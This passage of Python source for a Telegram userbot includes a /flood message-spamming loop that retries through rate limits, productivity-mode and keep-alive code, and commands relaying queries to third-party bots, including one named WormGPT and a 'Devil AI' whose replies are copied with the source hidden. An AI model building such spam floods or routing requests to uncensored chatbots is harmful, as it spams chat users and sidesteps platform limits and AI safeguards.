                        )
                    except Exception:
                        pass
                    await asyncio.sleep(e.seconds + 1)

                except Exception as e:
                    print(f"Flood error: {e}")
                    await asyncio.sleep(1)

        except asyncio.CancelledError:
            # Task was cancelled - flood stopped
            try:
                await confirmation.edit(
                    f"✅ **FLOOD STOPPED**\n\n"
                    f"📊 **Total messages sent:** {count}\n"
                    f"🔓 **Status:** Normal mode resumed"
                )
            except Exception:
                pass
            raise

    # Start the flood task
    task = asyncio.create_task(flood_loop())
    flood_tasks[chat_id] = {
        "task": task,
        "message": flood_message,
        "count": 0
    }

# ====== Stop flood command (/stop) for owner ======
@client.on(events.NewMessage(pattern=r'^/stop\s*$', outgoing=True))
async def handle_stop_flood_command(event):
    if not await is_owner(event):
        return

    chat_id = event.chat_id

    # Check if flood is running in this chat
    if chat_id not in flood_tasks:
        await event.reply("❌ **No flood running in this chat!**")
        return

    # Delete the stop command
    try:
        await event.delete()
    except Exception:
        pass

    # Get flood info
    flood_info = flood_tasks[chat_id]
    task = flood_info["task"]
    count = flood_info["count"]

    # Cancel the flood task
    task.cancel()

    # Wait for task to finish cancelling
    try:
        await task
    except asyncio.CancelledError:
        pass

    # Remove from active floods
    del flood_tasks[chat_id]

    # Send stop confirmation
    await client.send_message(
        chat_id,
        f"🛑 **FLOOD STOPPED**\n\n"
        f"📊 **Total messages sent:** {count}\n"
        f"✅ **Status:** Normal mode resumed\n\n"
        f"💡 **You can start a new flood with `/flood [message]`**"
    )

# ====== Productivity Mode Timer Function ======
async def productivity_mode_timer(duration_minutes: int):
    """Timer for productivity mode that auto-disables after specified time"""
    try:
        # Wait for the specified duration
        await asyncio.sleep(duration_minutes * 60)
        
        # Disable productivity mode
        productivity_mode["active"] = False
        productivity_mode["end_time"] = None
        productivity_mode["start_time"] = None
        productivity_mode["duration_minutes"] = 0
        productivity_mode["timer_task"] = None
        
        # Send notification only once
        if not productivity_mode["notified"]:
            productivity_mode["notified"] = True
            notification = (
                f"✅ **PRODUCTIVITY MODE ENDED**\n\n"
                f"⏰ **Duration Completed:** {duration_minutes} minutes\n"
                f"🎉 **Focus session finished successfully!**\n"
                f"💬 **You can now send messages normally**\n\n"
                f"🔄 **Use /pro <minutes> to start another session**"
            )
            await client.send_message('me', notification)
        
        # Reset notified flag for next session
        productivity_mode["notified"] = False
        
    except asyncio.CancelledError:
        # Timer was cancelled (shouldn't happen as we don't allow stopping)
        pass
    except Exception as e:
        print(f"Error in productivity timer: {e}")

# ====== /pro command - Start productivity mode ======
@client.on(events.NewMessage(pattern=r'^/pro\s+(\d+)\s*$', outgoing=True))
async def handle_productivity_mode_command(event):
    """Start productivity mode for specified minutes"""
    try:
        # Delete the command message
        await event.delete()
        
        # Parse duration
        duration_minutes = int(event.pattern_match.group(1))
        
        # Validate duration (1 minute to 480 minutes / 8 hours max)
        if duration_minutes < 1:
            await client.send_message('me', "❌ **Error:** Minimum duration is 1 minute")
            return
        if duration_minutes > 480:
            await client.send_message('me', "❌ **Error:** Maximum duration is 480 minutes (8 hours)")
            return
        
        # Check if already active
        if productivity_mode["active"]:
            remaining_seconds = int(productivity_mode["end_time"] - time.time())
            remaining_minutes = remaining_seconds // 60
            remaining_secs = remaining_seconds % 60
            
            notification = (
                f"⚠️ **PRODUCTIVITY MODE ALREADY ACTIVE**\n\n"
                f"⏰ **Time Remaining:** {remaining_minutes}m {remaining_secs}s\n"
                f"🔄 **Wait for current session to end**\n\n"
                f"💡 **Use /prostatus to check status**"
            )
            await client.send_message('me', notification)
            return
        
        # Activate productivity mode
        current_time = time.time()
        productivity_mode["active"] = True
        productivity_mode["start_time"] = current_time
        productivity_mode["end_time"] = current_time + (duration_minutes * 60)
        productivity_mode["duration_minutes"] = duration_minutes
        productivity_mode["notified"] = False
        
        # Start timer task
        timer_task = asyncio.create_task(productivity_mode_timer(duration_minutes))
        productivity_mode["timer_task"] = timer_task
        
        # Calculate end time for display
        end_time_str = time.strftime("%H:%M:%S", time.localtime(productivity_mode["end_time"]))
        
        # Send confirmation
        confirmation = (
            f"🚀 **PRODUCTIVITY MODE ACTIVATED**\n\n"
            f"⏰ **Duration:** {duration_minutes} minute{'s' if duration_minutes > 1 else ''}\n"
            f"🕐 **End Time:** {end_time_str}\n\n"
            f"🚫 **Messages blocked** (reading allowed)\n"
            f"📖 **Channels accessible**\n"
            f"🚪 **Auto-leave from new groups**\n"
            f"🔒 **Cannot stop before time ends**\n\n"
            f"✅ **Use /prostatus to check remaining time**\n\n"
            f"💪 **Stay focused! You got this!**"
        )
        await client.send_message('me', confirmation)
        
    except ValueError:
        await client.send_message('me', "❌ **Error:** Invalid time format. Use: /pro <minutes>")
    except Exception as e:
        await client.send_message('me', f"❌ **Error:** {str(e)}")

# ====== /prostatus command - Check productivity mode status ======
@client.on(events.NewMessage(pattern=r'^/prostatus\s*$', outgoing=True))
async def handle_productivity_status_command(event):
    """Check productivity mode status and remaining time"""
    try:
        # Delete the command message
        await event.delete()
        
        if not productivity_mode["active"]:
            status = (
                f"💤 **PRODUCTIVITY MODE: INACTIVE**\n\n"
                f"✅ **You can send messages normally**\n\n"
                f"💡 **Use /pro <minutes> to start focus mode**\n"
                f"📝 **Example:** /pro 30 (for 30 minutes)"
            )
            await client.send_message('me', status)
            return
        
        # Calculate remaining time
        remaining_seconds = int(productivity_mode["end_time"] - time.time())
        
        if remaining_seconds <= 0:
            # Mode should have ended but hasn't been cleaned up yet
            productivity_mode["active"] = False
            status = "✅ **Productivity mode has ended!**"
            await client.send_message('me', status)
            return
        
        remaining_minutes = remaining_seconds // 60
        remaining_secs = remaining_seconds % 60
        
        # Calculate elapsed time
        elapsed_seconds = int(time.time() - productivity_mode["start_time"])
        elapsed_minutes = elapsed_seconds // 60
        elapsed_secs = elapsed_seconds % 60
        
        # Calculate progress percentage
        total_duration = productivity_mode["duration_minutes"] * 60
        progress_pct = int((elapsed_seconds / total_duration) * 100)
        
        # Create progress bar
        bar_length = 20
        filled = int((progress_pct / 100) * bar_length)
        bar = "█" * filled + "░" * (bar_length - filled)
        
        # End time
        end_time_str = time.strftime("%H:%M:%S", time.localtime(productivity_mode["end_time"]))
        
        # Status message
        status = (
            f"🔥 **PRODUCTIVITY MODE: ACTIVE**\n\n"
            f"⏰ **Time Remaining:** {remaining_minutes}m {remaining_secs}s\n"
            f"⏱️ **Time Elapsed:** {elapsed_minutes}m {elapsed_secs}s\n"
            f"📊 **Progress:** {progress_pct}%\n"
            f"{bar}\n\n"
            f"🕐 **End Time:** {end_time_str}\n"
            f"🚫 **Messages:** Blocked\n"
            f"📖 **Channels:** Accessible\n"
            f"🚪 **Groups:** Auto-leave on join\n\n"
            f"💪 **Keep going! Stay focused!**"
        )
        await client.send_message('me', status)
        
    except Exception as e:
        await client.send_message('me', f"❌ **Error:** {str(e)}")

# ====== One-time interactive login ======
async def cleanup_locked_session():
    """Clean up locked session files"""
    try:
        session_files = [
            SESSION_PATH + ".session",
            SESSION_PATH + ".session-journal",
            SESSION_PATH + ".session-wal"
        ]
        for file_path in session_files:
            if os.path.exists(file_path):
                try:
                    os.remove(file_path)
                    print(f"Removed locked session file: {file_path}")
                except Exception as e:
                    print(f"Could not remove {file_path}: {e}")
    except Exception as e:
        print(f"Session cleanup error: {e}")

# ====== HTTP Keep-alive Server for Render 24/7 ======
async def handle_ping(request):
    """Handle ping requests to keep bot alive"""
    keepalive_stats["last_ping"] = datetime.now().isoformat()
    keepalive_stats["ping_count"] += 1
    
    return web.json_response({
        "status": "alive",
        "message": "I'm alive! 🤖",
        "bot_active": keepalive_stats["bot_active"],
        "uptime": keepalive_stats["started_at"],
        "ping_count": keepalive_stats["ping_count"],
        "self_ping_count": keepalive_stats["self_ping_count"],
        "timestamp": datetime.now().isoformat()
    })

async def handle_health(request):
    """Health check endpoint"""
    return web.json_response({
        "status": "healthy",
        "bot_active": keepalive_stats["bot_active"],
        "started_at": keepalive_stats["started_at"],
        "last_ping": keepalive_stats["last_ping"]
    })

async def handle_root(request):
    """Root endpoint with info"""
    return web.json_response({
        "service": "Telegram Userbot Keep-alive",
        "status": "running",
        "bot_active": keepalive_stats["bot_active"],
        "endpoints": {
            "ping": "/ping",
            "health": "/health",
            "stats": "/stats"
        }
    })

async def handle_stats(request):
    """Stats endpoint"""
    return web.json_response(keepalive_stats)

async def start_http_server():
    """Start HTTP server for keep-alive"""
    app = web.Application()
    app.router.add_get('/', handle_root)
    app.router.add_get('/ping', handle_ping)
    app.router.add_get('/health', handle_health)
    app.router.add_get('/stats', handle_stats)
    
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, '0.0.0.0', KEEPALIVE_PORT)
    await site.start()
    
    print(f"🌐 HTTP Keep-alive server started on port {KEEPALIVE_PORT}")
    if RENDER_EXTERNAL_URL:
        print(f"🔗 External URL: {RENDER_EXTERNAL_URL}")
    
    return runner

async def self_ping_loop():
    """Self-ping loop to keep Render service alive"""
    if not KEEPALIVE_ENABLED:
        return
    
    # Wait for HTTP server to start
    await asyncio.sleep(5)
    
    # Detect URL
    ping_url = RENDER_EXTERNAL_URL or f"http://localhost:{KEEPALIVE_PORT}"
    if not ping_url.startswith("http"):
        ping_url = f"https://{ping_url}"
    
    ping_url = ping_url.rstrip('/') + '/ping'
    
    print(f"🔄 Self-ping loop started - Target: {ping_url}")
    print(f"⏱️  Ping interval: {KEEPALIVE_INTERVAL} seconds")
    
    consecutive_failures = 0
    
    while True:
        try:
            # Random interval between 20-40 seconds
            interval = random.randint(20, 40)
            await asyncio.sleep(interval)
            
            # Self-ping
            try:
                response = requests.get(ping_url, timeout=10)
                if response.status_code == 200:
                    keepalive_stats["self_ping_count"] += 1
                    timestamp = datetime.now().strftime("%H:%M:%S")
                    if keepalive_stats["self_ping_count"] % 10 == 0:  # Log every 10th ping
                        print(f"💚 [{timestamp}] Self-ping #{keepalive_stats['self_ping_count']} successful")
                    consecutive_failures = 0
                else:
                    consecutive_failures += 1
                    print(f"⚠️ Self-ping failed: HTTP {response.status_code}")
            except Exception as e:
                consecutive_failures += 1
                if consecutive_failures <= 3:  # Only log first few failures
                    print(f"⚠️ Self-ping error: {str(e)[:50]}")
            
            # Alert if too many failures
            if consecutive_failures >= 5:
                print(f"🚨 ALERT: {consecutive_failures} consecutive self-ping failures!")
                consecutive_failures = 0
                
        except asyncio.CancelledError:
            print("🛑 Self-ping loop stopped")
            break
        except Exception as e:
            print(f"❌ Self-ping loop error: {e}")
            await asyncio.sleep(60)

async def connect_and_verify():
    """Connect to Telegram and verify authorization - NO interactive prompts"""
    try:
        print("🔌 Connecting to Telegram...")
        await client.connect()
        
        if await client.is_user_authorized():
            print("✅ Session authorized successfully!")
            return True
        
        # If we reach here, session string is invalid
        print("\n❌ ERROR: Session string is invalid or expired!")
        print("\n📋 Please do the following:")
        print("  1. Generate a new session string")
        print("  2. Update SESSION_STRING environment variable on Render")
        print("  3. Restart the service")
        print("\n💡 Use https://t.me/SessionGeneratorBot to get new session string")
        print("=" * 60)
        await client.disconnect()
        import sys
        sys.exit(1)
        
    except Exception as e:
        print(f"\n❌ Connection failed: {e}")
        print("\n📋 Possible issues:")
        print("  - Invalid API_ID or API_HASH")
        print("  - Invalid SESSION_STRING")
        print("  - Network connectivity issues")
        print("=" * 60)
        await client.disconnect()
        import sys
        sys.exit(1)

# ====== WormGPT command (/worm) for owner ======
@client.on(events.NewMessage(pattern=r'^/worm\s+(.+)$', outgoing=True))
async def handle_worm_command(event):
    if not await is_owner(event):
        return

    query = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "🐛 Processing WormGPT query...")

    try:
        async with client.conversation("@WormGpt_BJBot", timeout=150) as conv:
            # Send query to WormGPT bot
            await conv.send_message(query)

            await safe_edit(progress_msg, "🐛 Query sent, waiting for WormGPT response...")

            # Wait for initial bot response
            bot_response = None
            initial_text = None
            end_deadline = time.time() + 100  # 100 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)
                    
                    # Get the response text
                    if hasattr(m, 'raw_text') and m.raw_text:
                        bot_response = m
                        initial_text = m.raw_text
                        break
                    
                except asyncio.TimeoutError:
                    continue

            if not bot_response:
                await safe_edit(progress_msg, "🟥 WormGPT didn't respond in time.")
                return

            # Delete the progress message
            await progress_msg.delete()

            # Send initial response to user (e.g., "Thinking... ⏳")
            formatted_initial = f"🐛 **WormGPT Response:**\n\n{initial_text}"
            
            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    initial_sent = await reply_msg.reply(formatted_initial)
                except Exception:
                    initial_sent = await client.send_message(event.chat_id, formatted_initial)
            else:
                initial_sent = await client.send_message(event.chat_id, formatted_initial)

            # Now monitor for message edits for 30 seconds
            monitor_deadline = time.time() + 30
            last_text = initial_text
            
            while time.time() < monitor_deadline:
                try:
                    await asyncio.sleep(2)  # Check every 2 seconds
                    
                    # Fetch the message again to check for edits
                    try:
                        updated_msg = await client.get_messages(
                            entity="@WormGpt_BJBot",
                            ids=bot_response.id
                        )
                        
                        if updated_msg and hasattr(updated_msg, 'raw_text'):
                            current_text = updated_msg.raw_text
                            
                            # Check if message was edited
                            if current_text and current_text != last_text:
                                # Message was edited, send the new version
                                formatted_edited = f"🐛 **WormGPT Response (Updated):**\n\n{current_text}"
                                
                                if event.is_reply:
                                    try:
                                        reply_msg = await event.get_reply_message()
                                        await reply_msg.reply(formatted_edited)
                                    except Exception:
                                        await client.send_message(event.chat_id, formatted_edited)
                                else:
                                    await client.send_message(event.chat_id, formatted_edited)
                                
                                last_text = current_text
                    except Exception:
                        pass
                        
                except Exception:
                    continue

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, "❗ WormGPT request timed out")
        except:
            await client.send_message(event.chat_id, "❗ WormGPT request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❗ WormGPT query failed: {e}")
        except:
            await client.send_message(event.chat_id, f"❗ WormGPT query failed: {e}")



# ====== Devil AI command (/devil) for owner ======
@client.on(events.NewMessage(pattern=r'^/devil\s+(.+)$', outgoing=True))
async def handle_devil_command(event):
    if not await is_owner(event):
        return

    query = event.pattern_match.group(1).strip()
    
    # Delete command immediately
    await event.delete()

    # Show colorful processing animation
    devil_frames = [
        ("😈 Devil AI is Thinking", 15),
        ("🔮 Processing your query", 35),
        ("💭 Analyzing response", 55),
        ("🎯 Preparing final answer", 75),
        ("✨ Almost ready", 90)
    ]

    progress_msg = await client.send_message(event.chat_id, f"{YELLOW} {devil_frames[0][0]}... {devil_frames[0][1]}%\n{progress_bar(devil_frames[0][1])}")

    try:
        async with client.conversation("@Chat_gtp_ai_bot", timeout=180) as conv:
            # Send query to Devil AI bot
            await conv.send_message(query)

            # Animate through first few frames
            for frame_text, pct in devil_frames[1:3]:
                color = YELLOW if pct < 67 else GREEN
                await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
                await asyncio.sleep(0.8)

            # Wait for bot responses - collect all messages to forward
            all_response_messages = []
            thinking_phase = True
            end_deadline = time.time() + 150  # 2.5 minutes timeout
            last_response_time = time.time()

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)
                    last_response_time = time.time()
                    
                    if hasattr(m, 'raw_text') and m.raw_text:
                        response_text = m.raw_text.strip()
                        
                        # Skip thinking messages
                        if "thinking" in response_text.lower() or "⏳" in response_text:
                            thinking_phase = True
                            continue
                        
                        # Store the actual message object for forwarding
                        all_response_messages.append(m)
                        
                        # Check if this is a complete response (at least 5 lines or substantial content)
                        line_count = len(response_text.split('\n'))
                        word_count = len(response_text.split())
                        
                        if line_count >= 5 or word_count >= 50:
                            # This looks like the final response
                            # Wait a bit more to check if there are additional messages
                            await asyncio.sleep(2)
                            
                            # If no new messages in 5 seconds, we're done
                            if time.time() - last_response_time > 5:
                                break
                    
                except asyncio.TimeoutError:
                    # If we have collected responses and timeout, that's our final answer
                    if all_response_messages:
                        break
                    continue

            if not all_response_messages:
                await safe_edit(progress_msg, "🟥 Devil AI didn't respond in time.")
                return

            # Animate final frames
            for frame_text, pct in devil_frames[3:]:
                color = GREEN
                await safe_edit(progress_msg, f"{color} {frame_text}... {pct}%\n{progress_bar(pct)}")
                await asyncio.sleep(0.5)

            # Delete progress message
            await progress_msg.delete()

            # Forward all response messages without showing bot source
            # Copy-forward to preserve formatting but hide source
            for response_msg in all_response_messages:
                try:
                    # Copy the message content exactly as-is
                    if event.is_reply:
                        try:
                            reply_msg = await event.get_reply_message()
                            await client.send_message(
                                event.chat_id,
                                response_msg.text,
                                reply_to=reply_msg.id,
                                formatting_entities=response_msg.entities
                            )
                        except Exception:
                            await client.send_message(
                                event.chat_id,
                                response_msg.text,
                                formatting_entities=response_msg.entities
                            )
                    else:
                        await client.send_message(
                            event.chat_id,
                            response_msg.text,
                            formatting_entities=response_msg.entities
                        )
                except Exception as e:
                    # Fallback: send as plain text if formatting fails
                    if event.is_reply:
                        try:
                            reply_msg = await event.get_reply_message()
                            await reply_msg.reply(response_msg.text or response_msg.raw_text)
                        except Exception:
                            await client.send_message(event.chat_id, response_msg.text or response_msg.raw_text)
                    else:
                        await client.send_message(event.chat_id, response_msg.text or response_msg.raw_text)
            
            # Archive the @Chat_gtp_ai_bot
            try:
                bot_entity = await client.get_entity("@Chat_gtp_ai_bot")
                await client.edit_folder(bot_entity, folder=1)
            except Exception as e:
                print(f"Could not archive Devil AI bot: {e}")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Devil AI request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Devil AI query failed: {e}")


# ====== Wikipedia PDF command (/wiki) for owner ======
@client.on(events.NewMessage(pattern=r'^/wiki\s+(.+)$', outgoing=True))
async def handle_wiki_command(event):
    if not await is_owner(event):
        return

    query = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "📚 Fetching Wikipedia article...")

    try:
        async with client.conversation("@Wikipedia2PDF_Bot", timeout=180) as conv:
            # Step 1: Send /start command
            await conv.send_message("/start")
            await safe_edit(progress_msg, "📚 Initializing Wikipedia bot...")
            await asyncio.sleep(2)

            # Step 2: Wait for bot response with language button
            start_response = None
            try:
                start_response = await conv.get_response(timeout=15)
            except asyncio.TimeoutError:
                pass

            # Step 3: Look for "Set Language" button and click it
            if start_response and getattr(start_response, "buttons", None):
                await safe_edit(progress_msg, "📚 Setting language to English...")
                
                try:
                    buttons = start_response.buttons
                    language_clicked = False

                    # Look for "Set Language" or similar button
                    for row_idx, row in enumerate(buttons):
                        for col_idx, btn in enumerate(row):
                            btn_text = getattr(btn, "text", "").lower()
                            if "language" in btn_text or "set" in btn_text:
                                await start_response.click(row_idx, col_idx)
                                language_clicked = True
                                break
                        if language_clicked:
                            break

                    if not language_clicked:
                        # Try clicking first button as fallback
                        await start_response.click(0, 0)

                    await asyncio.sleep(2)

                except Exception as e:
                    print(f"Failed to click language button: {e}")

            # Step 4: Wait for language selection response and click English
            lang_response = None
            try:
                lang_response = await conv.get_response(timeout=15)
            except asyncio.TimeoutError:
                pass

            if lang_response and getattr(lang_response, "buttons", None):
                await safe_edit(progress_msg, "📚 Selecting English language...")
                
                try:
                    buttons = lang_response.buttons
                    english_clicked = False

                    # Look for English button
                    for row_idx, row in enumerate(buttons):
                        for col_idx, btn in enumerate(row):
                            btn_text = getattr(btn, "text", "").lower()
                            if "english" in btn_text or "🇬🇧" in btn_text or "🇺🇸" in btn_text:
                                await lang_response.click(row_idx, col_idx)
                                english_clicked = True
                                break
                        if english_clicked:
                            break

                    if not english_clicked:
                        # Try clicking first button as fallback
                        await lang_response.click(0, 0)

                    await asyncio.sleep(2)

                except Exception as e:
                    print(f"Failed to click English button: {e}")

            # Step 5: Send the actual Wikipedia query
            await safe_edit(progress_msg, "📚 Searching Wikipedia...")
            await conv.send_message(query)

            # Step 6: Wait for PDF response
            await safe_edit(progress_msg, "📚 Generating PDF...")
            pdf_msg = None
            end_deadline = time.time() + 150  # 2.5 minutes timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=30)

                    # Check if this is a PDF file
                    if getattr(m, "media", None):
                        media = m.media
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "pdf" in doc.mime_type:
                                pdf_msg = m
                                break

                except asyncio.TimeoutError:
                    continue

            if not pdf_msg:
                await safe_edit(progress_msg, "🟥 Wikipedia bot didn't send PDF in time.")
                return

            # Delete the progress message
            await progress_msg.delete()

            # Forward the PDF to owner
            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    await reply_msg.reply(file=pdf_msg.media, message="📚 **Wikipedia Article (PDF)**")
                except Exception:
                    await client.send_message(event.chat_id, file=pdf_msg.media, message="📚 **Wikipedia Article (PDF)**")
            else:
                await client.send_message(event.chat_id, file=pdf_msg.media, message="📚 **Wikipedia Article (PDF)**")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Wikipedia request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Wikipedia query failed: {e}")


# ====== Perplexity AI command (/per) for owner + approved ======
@client.on(events.NewMessage(pattern=r'^/per\s+(.+)$', outgoing=True))
async def handle_perplexity_command(event):
    sender = await event.get_sender()
    uid = int(sender.id)

    # ✅ Owner: allowed everywhere
    if await is_owner(event):
        allowed = True
    # ✅ Approved users: ONLY in DMs
    elif uid in approved_ids and event.is_private:
        allowed = True
    else:
        allowed = False

    if not allowed:
        return
    
    query = event.pattern_match.group(1).strip()

    # Delete command immediately only for owner (as before)
    if await is_owner(event):
        await event.delete()

    progress_msg = await client.send_message(event.chat_id, "🔮 Processing Perplexity query...")

    try:
        async with client.conversation("@askplexbot", timeout=150) as conv:
            # Send query to Perplexity bot
            await conv.send_message(query)

            await safe_edit(progress_msg, "🔮 Query sent, waiting for Perplexity response...")

            # Wait for initial bot response
            bot_response = None
            initial_text = None
            end_deadline = time.time() + 100  # 100 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)
                    
                    # Get the response text
                    if hasattr(m, 'raw_text') and m.raw_text:
                        bot_response = m
                        initial_text = m.raw_text
                        break
                    
                except asyncio.TimeoutError:
                    continue

            if not bot_response:
                await safe_edit(progress_msg, "🟥 Perplexity didn't respond in time.")
                return

            # Delete the progress message
            await progress_msg.delete()

            # Send initial response to user (e.g., "Thinking... ⏳")
            formatted_initial = f"🔮 **Perplexity AI Response:**\n\n{initial_text}"
            
            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    initial_sent = await reply_msg.reply(formatted_initial)
                except Exception:
                    initial_sent = await client.send_message(event.chat_id, formatted_initial)
            else:
                initial_sent = await client.send_message(event.chat_id, formatted_initial)

            # Now monitor for message edits for 30 seconds
            monitor_deadline = time.time() + 30
            last_text = initial_text
            
            while time.time() < monitor_deadline:
                try:
                    await asyncio.sleep(2)  # Check every 2 seconds
                    
                    # Fetch the message again to check for edits
                    try:
                        updated_msg = await client.get_messages(
                            entity="@askplexbot",
                            ids=bot_response.id
                        )
                        
                        if updated_msg and hasattr(updated_msg, 'raw_text'):
                            current_text = updated_msg.raw_text
                            
                            # Check if message was edited
                            if current_text and current_text != last_text:
                                # Message was edited, send the new version
                                formatted_edited = f"🔮 **Perplexity AI Response (Updated):**\n\n{current_text}"
                                
                                if event.is_reply:
                                    try:
                                        reply_msg = await event.get_reply_message()
                                        await reply_msg.reply(formatted_edited)
                                    except Exception:
                                        await client.send_message(event.chat_id, formatted_edited)
                                else:
                                    await client.send_message(event.chat_id, formatted_edited)
                                
                                last_text = current_text
                    except Exception:
                        pass
                        
                except Exception:
                    continue

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, "❗ Perplexity request timed out")
        except:
            await client.send_message(event.chat_id, "❗ Perplexity request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❗ Perplexity query failed: {e}")
        except:
            await client.send_message(event.chat_id, f"❗ Perplexity query failed: {e}")


# ====== Incoming handler for /per command - allows approved users to use it ======
@client.on(events.NewMessage(pattern=r'^/per\s+(.+)$', incoming=True))
async def handle_incoming_perplexity_command(event):
    """Handle /per command from approved users in DMs"""
    # Only handle private messages
    if not event.is_private:
        return
    
    # Get sender info
    sender = await event.get_sender()
    
    # Ignore bots
    if getattr(sender, "bot", False):
        return
    
    uid = int(sender.id)
    
    # Only allow approved users
    if uid not in approved_ids:
        return
    
    query = event.pattern_match.group(1).strip()

    # Send progress message (don't delete the user's command)
    progress_msg = await event.reply("🔮 Processing Perplexity query...")

    try:
        async with client.conversation("@askplexbot", timeout=150) as conv:
            # Send query to Perplexity bot
            await conv.send_message(query)

            await safe_edit(progress_msg, "🔮 Query sent, waiting for Perplexity response...")

            # Wait for initial bot response
            bot_response = None
            initial_text = None
            end_deadline = time.time() + 100  # 100 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)
                    
                    # Get the response text
                    if hasattr(m, 'raw_text') and m.raw_text:
                        bot_response = m
                        initial_text = m.raw_text
                        break
                    
                except asyncio.TimeoutError:
                    continue

            if not bot_response:
                await safe_edit(progress_msg, "🟥 Perplexity didn't respond in time.")
                return

            # Delete the progress message
            await progress_msg.delete()

            # Send initial response to user
            formatted_initial = f"🔮 **Perplexity AI Response:**\n\n{initial_text}"
            
            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    initial_sent = await reply_msg.reply(formatted_initial)
                except Exception:
                    initial_sent = await event.reply(formatted_initial)
            else:
                initial_sent = await event.reply(formatted_initial)

            # Now monitor for message edits for 30 seconds
            monitor_deadline = time.time() + 30
            last_text = initial_text
            
            while time.time() < monitor_deadline:
                try:
                    await asyncio.sleep(2)  # Check every 2 seconds
                    
                    # Fetch the message again to check for edits
                    try:
                        updated_msg = await client.get_messages(
                            entity="@askplexbot",
                            ids=bot_response.id
                        )
                        
                        if updated_msg and hasattr(updated_msg, 'raw_text'):
                            current_text = updated_msg.raw_text
                            
                            # Check if message was edited
                            if current_text and current_text != last_text:
                                # Message was edited, send the new version
                                formatted_edited = f"🔮 **Perplexity AI Response (Updated):**\n\n{current_text}"
                                
                                if event.is_reply:
                                    try:
                                        reply_msg = await event.get_reply_message()
                                        await reply_msg.reply(formatted_edited)
                                    except Exception:
                                        await event.reply(formatted_edited)
                                else:
                                    await event.reply(formatted_edited)
                                
                                last_text = current_text
                    except Exception:
                        pass
                        
                except Exception:
                    continue

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, "❗ Perplexity request timed out")
        except:
            await event.reply("❗ Perplexity request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❗ Perplexity query failed: {e}")
        except:
            await event.reply(f"❗ Perplexity query failed: {e}")


# REMOVED: Old commented incoming handler code below
# REMOVED: @client.on(events.NewMessage(pattern=r'^/per\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_perplexity_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     query = event.pattern_match.group(1).strip()

# REMOVED:     progress_msg = await event.reply("🔮 Processing Perplexity query...")

# REMOVED:     try:
# REMOVED:         async with client.conversation("@askplexbot", timeout=150) as conv:
# REMOVED:             # Send query to Perplexity bot
# REMOVED:             await conv.send_message(query)

# REMOVED:             await safe_edit(progress_msg, "🔮 Query sent, waiting for Perplexity response...")

# REMOVED:             # Wait for initial bot response
# REMOVED:             bot_response = None
# REMOVED:             initial_text = None
# REMOVED:             end_deadline = time.time() + 100  # 100 seconds timeout

# REMOVED:             while time.time() < end_deadline:
# REMOVED:                 try:
# REMOVED:                     m = await conv.get_response(timeout=20)
                    
# REMOVED:                     # Get the response text
# REMOVED:                     if hasattr(m, 'raw_text') and m.raw_text:
# REMOVED:                         bot_response = m
# REMOVED:                         initial_text = m.raw_text
# REMOVED:                         break
                    
# REMOVED:                 except asyncio.TimeoutError:
# REMOVED:                     continue

# REMOVED:             if not bot_response:
# REMOVED:                 await safe_edit(progress_msg, "🟥 Perplexity didn't respond in time.")
# REMOVED:                 return

# REMOVED:             # Delete the progress message
# REMOVED:             await progress_msg.delete()

# REMOVED:             # Send initial response to user
# REMOVED:             formatted_initial = f"🔮 **Perplexity AI Response:**\n\n{initial_text}"
            
# REMOVED:             if event.is_reply:
# REMOVED:                 try:
# REMOVED:                     reply_msg = await event.get_reply_message()
# REMOVED:                     initial_sent = await reply_msg.reply(formatted_initial)
# REMOVED:                 except Exception:
# REMOVED:                     initial_sent = await client.send_message(event.chat_id, formatted_initial)
# REMOVED:             else:
# REMOVED:                 initial_sent = await client.send_message(event.chat_id, formatted_initial)

# REMOVED:             # Now monitor for message edits for 30 seconds
# REMOVED:             monitor_deadline = time.time() + 30
# REMOVED:             last_text = initial_text
            
# REMOVED:             while time.time() < monitor_deadline:
# REMOVED:                 try:
# REMOVED:                     await asyncio.sleep(2)  # Check every 2 seconds
                    
# REMOVED:                     # Fetch the message again to check for edits
# REMOVED:                     try:
